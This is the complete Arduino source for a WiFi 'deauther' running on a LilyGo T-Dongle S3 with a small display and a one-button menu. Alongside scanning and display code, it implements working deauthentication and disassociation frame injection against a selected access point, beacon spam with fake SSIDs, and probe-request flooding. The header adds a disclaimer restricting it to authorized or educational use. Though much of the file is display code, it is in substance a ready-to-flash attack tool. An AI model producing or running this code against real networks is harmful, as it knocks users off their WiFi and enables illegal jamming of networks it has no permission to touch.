/*
 * WiFi Deauther for LilyGo T-Dongle S3
 * =====================================
 * Features: WiFi Scan, Deauth Attack, Beacon Spam, Probe Flood
 * Navigation: Single button (GPIO0) — short press = next, long press = select/stop
 *
 * ⚠️  DISCLAIMER: For educational and authorized testing ONLY.
 *     Deauthentication attacks are illegal on networks you don't own.
 *     Only use on your own networks with proper authorization.
 *
 * Display: Uses esp_lcd (NOT TFT_eSPI) — matches LilyGo factory firmware approach.
 * No external display libraries needed beyond ESP32 Arduino core.
 *
 * Arduino IDE Board Settings:
 *   Board:            ESP32S3 Dev Module
 *   Flash Size:       16MB (128Mb)
 *   Partition Scheme: 16M Flash (3MB APP/9.9MB FATFS)
 *   USB Mode:         Hardware CDC and JTAG
 *   Upload Mode:      UART0 / Hardware CDC
 *   PSRAM:            OPI PSRAM
 *   USB CDC On Boot:  Enabled
 *
 * T-Dongle-S3 Pin Reference:
 *   TFT MOSI:  GPIO3    TFT SCLK:  GPIO5
 *   TFT CS:    GPIO4    TFT DC:    GPIO2
 *   TFT RST:   GPIO1    TFT BL:    GPIO38  (active LOW)
 *   BOOT Btn:  GPIO0    LED:       GPIO39
 */

#include <Arduino.h>
#include <WiFi.h>
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include "esp_lcd_panel_io.h"
#include "esp_lcd_panel_ops.h"
#include "esp_lcd_panel_vendor.h"
#include "esp_lcd_st7735.h"
#include "driver/spi_master.h"
#include <string.h>
#include <stdlib.h>

// ─── Pin Definitions ────────────────────────────────────────────────────────
#define PIN_BUTTON    0
#define PIN_LED       39
#define PIN_TFT_BL    38   // Active LOW — LOW = backlight on
#define PIN_TFT_MOSI  3
#define PIN_TFT_SCLK  5
#define PIN_TFT_CS    4
#define PIN_TFT_DC    2
#define PIN_TFT_RST   1

// ─── Display dimensions ──────────────────────────────────────────────────────
#define LCD_W  160
#define LCD_H   80

// ─── Colour definitions (RGB565) ─────────────────────────────────────────────
#define C_BLACK   0x0000
#define C_WHITE   0xFFFF
#define C_CYAN    0x07FF
#define C_ORANGE  0xFD20
#define C_GREY    0x8410
#define C_GREEN   0x07E0
#define C_RED     0xF800
#define C_YELLOW  0xFFE0
#define C_BLUE    0x001F

#define C_BG      C_BLACK
#define C_TITLE   C_CYAN
#define C_SELECT  C_ORANGE
#define C_TEXT    C_WHITE
#define C_DIM     C_GREY
#define C_WARN    C_YELLOW

// ─── Button timing ───────────────────────────────────────────────────────────
#define BTN_SHORT_MS  50
#define BTN_LONG_MS   600

// ─── WiFi scan ───────────────────────────────────────────────────────────────
#define MAX_NETWORKS 16
struct Network {
  char    ssid[33];
  uint8_t bssid[6];
  int32_t rssi;
  uint8_t channel;
};
Network networks[MAX_NETWORKS];
int networkCount = 0;
int selectedNet  = 0;

// ─── Raw 802.11 frames ───────────────────────────────────────────────────────
static uint8_t deauthFrame[26] = {
  0xC0, 0x00, 0x00, 0x00,
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
  0x00,0x00,0x00,0x00,0x00,0x00,
  0x00,0x00,0x00,0x00,0x00,0x00,
  0x00,0x00, 0x01,0x00
};
static uint8_t disassocFrame[26] = {
  0xA0, 0x00, 0x00, 0x00,
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
  0x00,0x00,0x00,0x00,0x00,0x00,
  0x00,0x00,0x00,0x00,0x00,0x00,
  0x00,0x00, 0x08,0x00
};

// ─── State machine ────────────────────────────────────────────────────────────
enum State {
  STATE_MENU,
  STATE_SCANNING,
  STATE_NET_SELECT,
  STATE_DEAUTH_RUNNING,
  STATE_BEACON_RUNNING,
  STATE_PROBE_RUNNING,
  STATE_RESULT
};
State currentState = STATE_MENU;

const char* menuItems[] = { "WiFi Scan", "Deauth Attack", "Beacon Spam", "Probe Flood" };
const int   MENU_COUNT  = 4;
int         menuCursor  = 0;

bool          attackRunning = false;
unsigned long attackPackets = 0;
unsigned long attackStart   = 0;

const char* beaconSSIDs[] = {
  "FBI Surveillance Van", "NSA_MonitoringUnit", "DEA_Operations",
  "Unmarked Police Van",  "Pretty Fly for a WiFi", "Bill Wi the Science Fi",
  "Abraham Linksys",      "WuTang LAN",            "Silence of the LANs",
  "The LAN Before Time",  "The Promised LAN",       "Router? I Hardly Know Her",
  "Tell My WiFi Love Her","404 Network Unavailable","Loading...",
  "Not the Droids U Want"
};
const int BEACON_SSID_COUNT = 16;

bool     btnLastState = HIGH;
uint32_t btnPressTime = 0;
bool     shortPressed = false;
bool     longPressed  = false;

// ─── esp_lcd handles ─────────────────────────────────────────────────────────
static esp_lcd_panel_handle_t    panel = NULL;
static esp_lcd_panel_io_handle_t io    = NULL;

// ─── Framebuffer (full screen) ───────────────────────────────────────────────
static uint16_t fb[LCD_W * LCD_H];

// ─────────────────────────────────────────────────────────────────────────────
//  DISPLAY PRIMITIVES
//  All drawing goes to fb[], then flushFB() pushes to panel.
//  Colours are byte-swapped for little-endian transfer.
// ─────────────────────────────────────────────────────────────────────────────

// Swap bytes for little-endian panel
static inline uint16_t col(uint16_t c) { return (c >> 8) | (c << 8); }

void flushFB() {
  esp_lcd_panel_draw_bitmap(panel, 0, 0, LCD_W, LCD_H, fb);
}

void fillScreen(uint16_t c) {
  uint16_t sc = col(c);
  for (int i = 0; i < LCD_W * LCD_H; i++) fb[i] = sc;
}

void drawPixel(int x, int y, uint16_t c) {
  if (x < 0 || x >= LCD_W || y < 0 || y >= LCD_H) return;
  fb[y * LCD_W + x] = col(c);
}

void fillRect(int x, int y, int w, int h, uint16_t c) {
  uint16_t sc = col(c);
  for (int row = y; row < y + h && row < LCD_H; row++)
    for (int cx = x; cx < x + w && cx < LCD_W; cx++)
      if (cx >= 0 && row >= 0) fb[row * LCD_W + cx] = sc;
}

// ─── Minimal 5x7 bitmap font ─────────────────────────────────────────────────
// Standard 5x7 font glyphs for ASCII 32-126
static const uint8_t font5x7[][5] = {
  {0x00,0x00,0x00,0x00,0x00}, // 32 space
  {0x00,0x00,0x5F,0x00,0x00}, // 33 !
  {0x00,0x07,0x00,0x07,0x00}, // 34 "
  {0x14,0x7F,0x14,0x7F,0x14}, // 35 #
  {0x24,0x2A,0x7F,0x2A,0x12}, // 36 $
  {0x23,0x13,0x08,0x64,0x62}, // 37 %
  {0x36,0x49,0x55,0x22,0x50}, // 38 &
  {0x00,0x05,0x03,0x00,0x00}, // 39 '
  {0x00,0x1C,0x22,0x41,0x00}, // 40 (
  {0x00,0x41,0x22,0x1C,0x00}, // 41 )
  {0x14,0x08,0x3E,0x08,0x14}, // 42 *
  {0x08,0x08,0x3E,0x08,0x08}, // 43 +
  {0x00,0x50,0x30,0x00,0x00}, // 44 ,
  {0x08,0x08,0x08,0x08,0x08}, // 45 -
  {0x00,0x60,0x60,0x00,0x00}, // 46 .
  {0x20,0x10,0x08,0x04,0x02}, // 47 /
  {0x3E,0x51,0x49,0x45,0x3E}, // 48 0
  {0x00,0x42,0x7F,0x40,0x00}, // 49 1
  {0x42,0x61,0x51,0x49,0x46}, // 50 2
  {0x21,0x41,0x45,0x4B,0x31}, // 51 3
  {0x18,0x14,0x12,0x7F,0x10}, // 52 4
  {0x27,0x45,0x45,0x45,0x39}, // 53 5
  {0x3C,0x4A,0x49,0x49,0x30}, // 54 6
  {0x01,0x71,0x09,0x05,0x03}, // 55 7
  {0x36,0x49,0x49,0x49,0x36}, // 56 8
  {0x06,0x49,0x49,0x29,0x1E}, // 57 9
  {0x00,0x36,0x36,0x00,0x00}, // 58 :
  {0x00,0x56,0x36,0x00,0x00}, // 59 ;
  {0x08,0x14,0x22,0x41,0x00}, // 60 <
  {0x14,0x14,0x14,0x14,0x14}, // 61 =
  {0x00,0x41,0x22,0x14,0x08}, // 62 >
  {0x02,0x01,0x51,0x09,0x06}, // 63 ?
  {0x32,0x49,0x79,0x41,0x3E}, // 64 @
  {0x7E,0x11,0x11,0x11,0x7E}, // 65 A
  {0x7F,0x49,0x49,0x49,0x36}, // 66 B
  {0x3E,0x41,0x41,0x41,0x22}, // 67 C
  {0x7F,0x41,0x41,0x22,0x1C}, // 68 D
  {0x7F,0x49,0x49,0x49,0x41}, // 69 E
  {0x7F,0x09,0x09,0x09,0x01}, // 70 F
  {0x3E,0x41,0x49,0x49,0x7A}, // 71 G
  {0x7F,0x08,0x08,0x08,0x7F}, // 72 H
  {0x00,0x41,0x7F,0x41,0x00}, // 73 I
  {0x20,0x40,0x41,0x3F,0x01}, // 74 J
  {0x7F,0x08,0x14,0x22,0x41}, // 75 K
  {0x7F,0x40,0x40,0x40,0x40}, // 76 L
  {0x7F,0x02,0x0C,0x02,0x7F}, // 77 M
  {0x7F,0x04,0x08,0x10,0x7F}, // 78 N
  {0x3E,0x41,0x41,0x41,0x3E}, // 79 O
  {0x7F,0x09,0x09,0x09,0x06}, // 80 P
  {0x3E,0x41,0x51,0x21,0x5E}, // 81 Q
  {0x7F,0x09,0x19,0x29,0x46}, // 82 R
  {0x46,0x49,0x49,0x49,0x31}, // 83 S
  {0x01,0x01,0x7F,0x01,0x01}, // 84 T
  {0x3F,0x40,0x40,0x40,0x3F}, // 85 U
  {0x1F,0x20,0x40,0x20,0x1F}, // 86 V
  {0x3F,0x40,0x38,0x40,0x3F}, // 87 W
  {0x63,0x14,0x08,0x14,0x63}, // 88 X
  {0x07,0x08,0x70,0x08,0x07}, // 89 Y
  {0x61,0x51,0x49,0x45,0x43}, // 90 Z
  {0x00,0x7F,0x41,0x41,0x00}, // 91 [
  {0x02,0x04,0x08,0x10,0x20}, // 92 backslash
  {0x00,0x41,0x41,0x7F,0x00}, // 93 ]
  {0x04,0x02,0x01,0x02,0x04}, // 94 ^
  {0x40,0x40,0x40,0x40,0x40}, // 95 _
  {0x00,0x01,0x02,0x04,0x00}, // 96 `
  {0x20,0x54,0x54,0x54,0x78}, // 97 a
  {0x7F,0x48,0x44,0x44,0x38}, // 98 b
  {0x38,0x44,0x44,0x44,0x20}, // 99 c
  {0x38,0x44,0x44,0x48,0x7F}, // 100 d
  {0x38,0x54,0x54,0x54,0x18}, // 101 e
  {0x08,0x7E,0x09,0x01,0x02}, // 102 f
  {0x0C,0x52,0x52,0x52,0x3E}, // 103 g
  {0x7F,0x08,0x04,0x04,0x78}, // 104 h
  {0x00,0x44,0x7D,0x40,0x00}, // 105 i
  {0x20,0x40,0x44,0x3D,0x00}, // 106 j
  {0x7F,0x10,0x28,0x44,0x00}, // 107 k
  {0x00,0x41,0x7F,0x40,0x00}, // 108 l
  {0x7C,0x04,0x18,0x04,0x78}, // 109 m
  {0x7C,0x08,0x04,0x04,0x78}, // 110 n
  {0x38,0x44,0x44,0x44,0x38}, // 111 o
  {0x7C,0x14,0x14,0x14,0x08}, // 112 p
  {0x08,0x14,0x14,0x18,0x7C}, // 113 q
  {0x7C,0x08,0x04,0x04,0x08}, // 114 r
  {0x48,0x54,0x54,0x54,0x20}, // 115 s
  {0x04,0x3F,0x44,0x40,0x20}, // 116 t
  {0x3C,0x40,0x40,0x20,0x7C}, // 117 u
  {0x1C,0x20,0x40,0x20,0x1C}, // 118 v
  {0x3C,0x40,0x30,0x40,0x3C}, // 119 w
  {0x44,0x28,0x10,0x28,0x44}, // 120 x
  {0x0C,0x50,0x50,0x50,0x3C}, // 121 y
  {0x44,0x64,0x54,0x4C,0x44}, // 122 z
  {0x00,0x08,0x36,0x41,0x00}, // 123 {
  {0x00,0x00,0x7F,0x00,0x00}, // 124 |
  {0x00,0x41,0x36,0x08,0x00}, // 125 }
  {0x10,0x08,0x08,0x10,0x08}, // 126 ~
};

// Draw a single character at pixel position, scale 1 or 2
void drawChar(int x, int y, char c, uint16_t fg, int scale = 1) {
  if (c < 32 || c > 126) c = '?';
  const uint8_t* glyph = font5x7[c - 32];
  for (int col = 0; col < 5; col++) {
    uint8_t line = glyph[col];
    for (int row = 0; row < 7; row++) {
      if (line & (1 << row)) {
        if (scale == 1) drawPixel(x + col, y + row, fg);
        else fillRect(x + col*scale, y + row*scale, scale, scale, fg);
      }
    }
  }
}

// Draw a string, returns end x position
int drawStr(int x, int y, const char* s, uint16_t fg, int scale = 1) {
  while (*s) {
    drawChar(x, y, *s++, fg, scale);
    x += (5 + 1) * scale;
  }
  return x;
}

// Draw string centred in width w at x offset ox
void drawStrCentre(int ox, int w, int y, const char* s, uint16_t fg, int scale = 1) {
  int len = strlen(s) * (5 + 1) * scale;
  int x   = ox + (w - len) / 2;
  drawStr(x, y, s, fg, scale);
}

// Draw a horizontal line
void hline(int x, int y, int w, uint16_t c) {
  fillRect(x, y, w, 1, c);
}

// ─────────────────────────────────────────────────────────────────────────────
//  SCREEN DRAWING
// ─────────────────────────────────────────────────────────────────────────────

void drawMenu() {
  fillScreen(C_BG);
  // Title bar
  fillRect(0, 0, LCD_W, 13, C_TITLE);
  drawStrCentre(0, LCD_W, 3, "T-Dongle Deauther", C_BG);
  // Menu items
  for (int i = 0; i < MENU_COUNT; i++) {
    int y = 16 + i * 13;
    if (i == menuCursor) {
      fillRect(0, y - 1, LCD_W, 11, C_SELECT);
      drawStr(4, y + 1, menuItems[i], C_BG);
    } else {
      drawStr(4, y + 1, menuItems[i], C_TEXT);
    }
  }
  // Hint
  drawStrCentre(0, LCD_W, 71, "Short=next  Long=select", C_DIM);
  flushFB();
}

void drawNetSelect() {
  fillScreen(C_BG);
  fillRect(0, 0, LCD_W, 13, C_GREEN);
  char hdr[24];
  snprintf(hdr, sizeof(hdr), "Networks (%d found)", networkCount);
  drawStrCentre(0, LCD_W, 3, hdr, C_BG);

  if (networkCount == 0) {
    drawStrCentre(0, LCD_W, 38, "No networks!", C_RED);
  } else {
    Network& n = networks[selectedNet];
    char ssidBuf[22];
    strncpy(ssidBuf, n.ssid, 21); ssidBuf[21] = '\0';
    drawStr(4, 16, "Target:", C_DIM);
    drawStr(4, 25, ssidBuf, C_SELECT);
    char macBuf[20];
    snprintf(macBuf, sizeof(macBuf), "%02X:%02X:%02X:%02X:%02X:%02X",
             n.bssid[0], n.bssid[1], n.bssid[2],
             n.bssid[3], n.bssid[4], n.bssid[5]);
    drawStr(4, 35, macBuf, C_DIM);
    char chRssi[20];
    snprintf(chRssi, sizeof(chRssi), "CH:%d  RSSI:%d", n.channel, n.rssi);
    drawStr(4, 45, chRssi, C_DIM);
    // Selector arrows
    char nav[20];
    snprintf(nav, sizeof(nav), "<%d/%d>", selectedNet + 1, networkCount);
    drawStrCentre(0, LCD_W, 55, nav, C_YELLOW);
  }
  drawStrCentre(0, LCD_W, 71, "Short=next  Long=attack", C_WARN);
  flushFB();
}

void drawScanResult() {
  fillScreen(C_BG);
  fillRect(0, 0, LCD_W, 13, C_TITLE);
  drawStrCentre(0, LCD_W, 3, "Scan Result", C_BG);
  char found[24];
  snprintf(found, sizeof(found), "Found: %d networks", networkCount);
  drawStr(4, 16, found, C_GREEN);
  int show = networkCount < 4 ? networkCount : 4;
  for (int i = 0; i < show; i++) {
    char buf[18];
    strncpy(buf, networks[i].ssid, 17); buf[17] = '\0';
    drawStr(4, 27 + i * 10, buf, i == selectedNet ? C_SELECT : C_DIM);
  }
  drawStrCentre(0, LCD_W, 71, "Long=back", C_DIM);
  flushFB();
}

void drawAttackScreen(const char* label) {
  fillScreen(C_BG);
  fillRect(0, 0, LCD_W, 13, C_RED);
  char hdr[24];
  snprintf(hdr, sizeof(hdr), ">> %s <<", label);
  drawStrCentre(0, LCD_W, 3, hdr, C_WHITE);

  if (currentState == STATE_DEAUTH_RUNNING && networkCount > 0) {
    Network& n = networks[selectedNet];
    char ssidBuf[22];
    strncpy(ssidBuf, n.ssid, 21); ssidBuf[21] = '\0';
    drawStr(4, 16, "Target:", C_TEXT);
    drawStr(4, 26, ssidBuf, C_SELECT);
    char macBuf[20];
    snprintf(macBuf, sizeof(macBuf), "%02X:%02X:%02X:%02X:%02X:%02X",
             n.bssid[0], n.bssid[1], n.bssid[2],
             n.bssid[3], n.bssid[4], n.bssid[5]);
    drawStr(4, 36, macBuf, C_DIM);
  } else {
    drawStr(4, 26, "Broadcasting...", C_DIM);
  }
  char pkts[24];
  snprintf(pkts, sizeof(pkts), "Pkts: %lu", attackPackets);
  drawStr(4, 50, pkts, C_YELLOW);
  drawStrCentre(0, LCD_W, 71, "Long press = STOP", C_WARN);
  flushFB();
}

void drawScanning() {
  fillScreen(C_BG);
  drawStrCentre(0, LCD_W, 30, "Scanning...", C_TITLE);
  drawStrCentre(0, LCD_W, 45, "Please wait", C_DIM);
  flushFB();
}

void drawSplash() {
  fillScreen(C_BG);
  fillRect(0, 0, LCD_W, 13, C_CYAN);
  drawStrCentre(0, LCD_W, 3, "T-Dongle-S3", C_BG);
  drawStrCentre(0, LCD_W, 22, "WiFi Tool v2.0", C_TITLE, 1);
  hline(10, 34, LCD_W - 20, C_DIM);
  drawStrCentre(0, LCD_W, 40, "Authorized use ONLY", C_WARN);
  drawStrCentre(0, LCD_W, 55, "Educational purposes", C_DIM);
  flushFB();
}

// ─────────────────────────────────────────────────────────────────────────────
//  DISPLAY INIT
// ─────────────────────────────────────────────────────────────────────────────
void initDisplay() {
  // Backlight OFF during init (active LOW, so HIGH = off)
  pinMode(PIN_TFT_BL, OUTPUT);
  digitalWrite(PIN_TFT_BL, HIGH);

  spi_bus_config_t spi_cfg = {
    .mosi_io_num   = PIN_TFT_MOSI,
    .miso_io_num   = -1,
    .sclk_io_num   = PIN_TFT_SCLK,
    .quadwp_io_num = -1,
    .quadhd_io_num = -1,
    .max_transfer_sz = LCD_W * LCD_H * sizeof(uint16_t),
  };
  ESP_ERROR_CHECK(spi_bus_initialize(SPI2_HOST, &spi_cfg, SPI_DMA_CH_AUTO));

  esp_lcd_panel_io_spi_config_t io_cfg = {
    .cs_gpio_num        = PIN_TFT_CS,
    .dc_gpio_num        = PIN_TFT_DC,
    .spi_mode           = 0,
    .pclk_hz            = 27 * 1000 * 1000,
    .trans_queue_depth  = 10,
    .lcd_cmd_bits       = 8,
    .lcd_param_bits     = 8,
  };
  ESP_ERROR_CHECK(esp_lcd_new_panel_io_spi((esp_lcd_spi_bus_handle_t)SPI2_HOST, &io_cfg, &io));

  esp_lcd_panel_dev_config_t panel_cfg = {
    .reset_gpio_num = PIN_TFT_RST,
    .color_space    = ESP_LCD_COLOR_SPACE_BGR,
    .bits_per_pixel = 16,
  };
  ESP_ERROR_CHECK(esp_lcd_new_panel_st7735(io, &panel_cfg, &panel));
  ESP_ERROR_CHECK(esp_lcd_panel_reset(panel));
  ESP_ERROR_CHECK(esp_lcd_panel_init(panel));
  ESP_ERROR_CHECK(esp_lcd_panel_invert_color(panel, true));

  // Landscape: 1px X gap, 26px Y gap, swap XY, mirror Y
  esp_lcd_panel_set_gap(panel, 1, 26);
  esp_lcd_panel_swap_xy(panel, true);
  esp_lcd_panel_mirror(panel, false, true);

  ESP_ERROR_CHECK(esp_lcd_panel_disp_on_off(panel, true));

  // Clear to black before turning backlight on
  fillScreen(C_BG);
  flushFB();
  delay(50);

  // Backlight ON (active LOW = LOW)
  digitalWrite(PIN_TFT_BL, LOW);
}

// ─────────────────────────────────────────────────────────────────────────────
//  BUTTON
// ─────────────────────────────────────────────────────────────────────────────
void handleButton() {
  bool state = digitalRead(PIN_BUTTON);
  if (state == LOW && btnLastState == HIGH) {
    btnPressTime = millis();
  }
  if (state == HIGH && btnLastState == LOW) {
    uint32_t dur = millis() - btnPressTime;
    if (dur >= BTN_SHORT_MS && dur < BTN_LONG_MS) shortPressed = true;
    else if (dur >= BTN_LONG_MS)                  longPressed  = true;
  }
  btnLastState = state;
}

// ─────────────────────────────────────────────────────────────────────────────
//  WIFI
// ─────────────────────────────────────────────────────────────────────────────
void doScan() {
  drawScanning();
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(200);
  int n = WiFi.scanNetworks(false, true);
  networkCount = n < MAX_NETWORKS ? n : MAX_NETWORKS;
  for (int i = 0; i < networkCount; i++) {
    strncpy(networks[i].ssid, WiFi.SSID(i).c_str(), 32);
    networks[i].ssid[32] = '\0';
    memcpy(networks[i].bssid, WiFi.BSSID(i), 6);
    networks[i].rssi    = WiFi.RSSI(i);
    networks[i].channel = WiFi.channel(i);
  }
  WiFi.scanDelete();
}

void wifiInitRaw() {
  WiFi.mode(WIFI_AP);
  WiFi.softAP("deauther", "password", 1, 1);
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
}

void sendDeauthFrames() {
  if (networkCount == 0) return;
  Network& n = networks[selectedNet];
  esp_wifi_set_channel(n.channel, WIFI_SECOND_CHAN_NONE);
  memcpy(&deauthFrame[10],   n.bssid, 6);
  memcpy(&deauthFrame[16],   n.bssid, 6);
  memcpy(&disassocFrame[10], n.bssid, 6);
  memcpy(&disassocFrame[16], n.bssid, 6);
  esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame,   sizeof(deauthFrame),   false); attackPackets++;
  esp_wifi_80211_tx(WIFI_IF_AP, disassocFrame, sizeof(disassocFrame), false); attackPackets++;
  memcpy(&deauthFrame[4],  n.bssid, 6);
  memset(&deauthFrame[10], 0xFF, 6);
  esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false); attackPackets++;
  memset(&deauthFrame[4],  0xFF, 6);
  memcpy(&deauthFrame[10], n.bssid, 6);
  memcpy(&deauthFrame[16], n.bssid, 6);
  delayMicroseconds(500);
}

void sendBeaconFrames() {
  static uint8_t chan = 1, ssidIdx = 0;
  esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE);
  const char* ssid = beaconSSIDs[ssidIdx];
  uint8_t ssidLen  = strlen(ssid);
  uint8_t bssid[6];
  for (int i = 0; i < 6; i++) bssid[i] = random(256);
  bssid[0] = (bssid[0] & 0xFE) | 0x02;
  uint8_t frame[128]; memset(frame, 0, sizeof(frame));
  int pos = 0;
  frame[pos++]=0x80; frame[pos++]=0x00;
  frame[pos++]=0x00; frame[pos++]=0x00;
  memset(&frame[pos],0xFF,6); pos+=6;
  memcpy(&frame[pos],bssid,6); pos+=6;
  memcpy(&frame[pos],bssid,6); pos+=6;
  frame[pos++]=0x00; frame[pos++]=0x00;
  uint64_t ts=esp_timer_get_time(); memcpy(&frame[pos],&ts,8); pos+=8;
  frame[pos++]=0x64; frame[pos++]=0x00;
  frame[pos++]=0x31; frame[pos++]=0x04;
  frame[pos++]=0x00; frame[pos++]=ssidLen;
  memcpy(&frame[pos],ssid,ssidLen); pos+=ssidLen;
  frame[pos++]=0x01; frame[pos++]=0x08;
  frame[pos++]=0x82; frame[pos++]=0x84; frame[pos++]=0x8B; frame[pos++]=0x96;
  frame[pos++]=0x0C; frame[pos++]=0x12; frame[pos++]=0x24; frame[pos++]=0x48;
  frame[pos++]=0x03; frame[pos++]=0x01; frame[pos++]=chan;
  esp_wifi_80211_tx(WIFI_IF_AP, frame, pos, false); attackPackets++;
  ssidIdx=(ssidIdx+1)%BEACON_SSID_COUNT; chan=(chan%13)+1;
  delay(2);
}

void sendProbeFrames() {
  static uint8_t chan = 1;
  esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE);
  uint8_t src[6];
  for (int i=0;i<6;i++) src[i]=random(256);
  src[0]=(src[0]&0xFE)|0x02;
  uint8_t frame[64]; memset(frame,0,sizeof(frame));
  int pos=0;
  frame[pos++]=0x40; frame[pos++]=0x00;
  frame[pos++]=0x00; frame[pos++]=0x00;
  memset(&frame[pos],0xFF,6); pos+=6;
  memcpy(&frame[pos],src,6); pos+=6;
  memset(&frame[pos],0xFF,6); pos+=6;
  frame[pos++]=0x00; frame[pos++]=0x00;
  frame[pos++]=0x00; frame[pos++]=0x00;
  frame[pos++]=0x01; frame[pos++]=0x04;
  frame[pos++]=0x02; frame[pos++]=0x04; frame[pos++]=0x0B; frame[pos++]=0x16;
  esp_wifi_80211_tx(WIFI_IF_AP, frame, pos, false); attackPackets++;
  chan=(chan%13)+1;
  delayMicroseconds(800);
}

// ─────────────────────────────────────────────────────────────────────────────
//  SETUP
// ─────────────────────────────────────────────────────────────────────────────
void setup() {
  Serial.begin(115200);
  Serial.println("Booting T-Dongle Deauther v2.0");

  pinMode(PIN_LED,    OUTPUT); digitalWrite(PIN_LED, LOW);
  pinMode(PIN_BUTTON, INPUT_PULLUP);

  initDisplay();

  drawSplash();
  delay(2000);
  drawMenu();
}

// ─────────────────────────────────────────────────────────────────────────────
//  LOOP
// ─────────────────────────────────────────────────────────────────────────────
void loop() {
  handleButton();

  // ── Short press ──────────────────────────────────────────────────────────
  if (shortPressed) {
    shortPressed = false;
    switch (currentState) {
      case STATE_MENU:
        menuCursor = (menuCursor + 1) % MENU_COUNT;
        drawMenu();
        break;
      case STATE_NET_SELECT:
        if (networkCount > 0) {
          selectedNet = (selectedNet + 1) % networkCount;
          drawNetSelect();
        }
        break;
      case STATE_RESULT:
        currentState = STATE_MENU;
        menuCursor = 0;
        drawMenu();
        break;
      default: break;
    }
  }

  // ── Long press ───────────────────────────────────────────────────────────
  if (longPressed) {
    longPressed = false;
    switch (currentState) {

      case STATE_MENU:
        if (menuCursor == 0) {
          // WiFi Scan
          currentState = STATE_SCANNING;
          doScan();
          if (networkCount > 0) {
            selectedNet  = 0;
            currentState = STATE_NET_SELECT;
            drawNetSelect();
          } else {
            currentState = STATE_MENU;
            fillScreen(C_BG);
            drawStrCentre(0, LCD_W, 35, "No networks found", C_RED);
            flushFB();
            delay(1500);
            drawMenu();
          }
        } else if (menuCursor == 1) {
          // Deauth — scan first if needed
          if (networkCount == 0) {
            currentState = STATE_SCANNING;
            doScan();
          }
          if (networkCount > 0) {
            selectedNet  = 0;
            currentState = STATE_NET_SELECT;
            drawNetSelect();
          } else {
            fillScreen(C_BG);
            drawStrCentre(0, LCD_W, 35, "No networks found", C_RED);
            flushFB();
            delay(1500);
            drawMenu();
          }
        } else if (menuCursor == 2) {
          // Beacon Spam — start immediately
          wifiInitRaw();
          currentState  = STATE_BEACON_RUNNING;
          attackRunning = true;
          attackPackets = 0;
          attackStart   = millis();
          drawAttackScreen("BEACON SPAM");
        } else if (menuCursor == 3) {
          // Probe Flood — start immediately
          wifiInitRaw();
          currentState  = STATE_PROBE_RUNNING;
          attackRunning = true;
          attackPackets = 0;
          attackStart   = millis();
          drawAttackScreen("PROBE FLOOD");
        }
        break;

      case STATE_NET_SELECT:
        // Launch deauth on selected network
        wifiInitRaw();
        currentState  = STATE_DEAUTH_RUNNING;
        attackRunning = true;
        attackPackets = 0;
        attackStart   = millis();
        drawAttackScreen("DEAUTH");
        break;

      case STATE_DEAUTH_RUNNING:
      case STATE_BEACON_RUNNING:
      case STATE_PROBE_RUNNING:
        // Stop attack
        attackRunning = false;
        WiFi.mode(WIFI_OFF);
        currentState = STATE_RESULT;
        {
          unsigned long secs = (millis() - attackStart) / 1000;
          fillScreen(C_BG);
          fillRect(0, 0, LCD_W, 13, C_GREEN);
          drawStrCentre(0, LCD_W, 3, "Attack Stopped", C_BG);
          char pkts[24];
          snprintf(pkts, sizeof(pkts), "Packets: %lu", attackPackets);
          drawStr(4, 20, pkts, C_TEXT);
          char dur[24];
          snprintf(dur, sizeof(dur), "Duration: %lus", secs);
          drawStr(4, 32, dur, C_DIM);
          drawStrCentre(0, LCD_W, 71, "Short press = menu", C_WARN);
          flushFB();
        }
        break;

      case STATE_RESULT:
        currentState = STATE_MENU;
        menuCursor = 0;
        drawMenu();
        break;

      default: break;
    }
  }

  // ── Attack loop ──────────────────────────────────────────────────────────
  if (attackRunning) {
    switch (currentState) {
      case STATE_DEAUTH_RUNNING:  sendDeauthFrames(); break;
      case STATE_BEACON_RUNNING:  sendBeaconFrames(); break;
      case STATE_PROBE_RUNNING:   sendProbeFrames();  break;
      default: break;
    }
    // Update packet counter on screen every 200ms
    static uint32_t lastUpdate = 0;
    if (millis() - lastUpdate > 200) {
      lastUpdate = millis();
      digitalWrite(PIN_LED, !digitalRead(PIN_LED)); // blink LED
      // Update just the packet count line
      fillRect(0, 48, LCD_W, 10, C_BG);
      char pkts[24];
      snprintf(pkts, sizeof(pkts), "Pkts: %lu", attackPackets);
      drawStr(4, 50, pkts, C_YELLOW);
      flushFB();
    }
  }
}
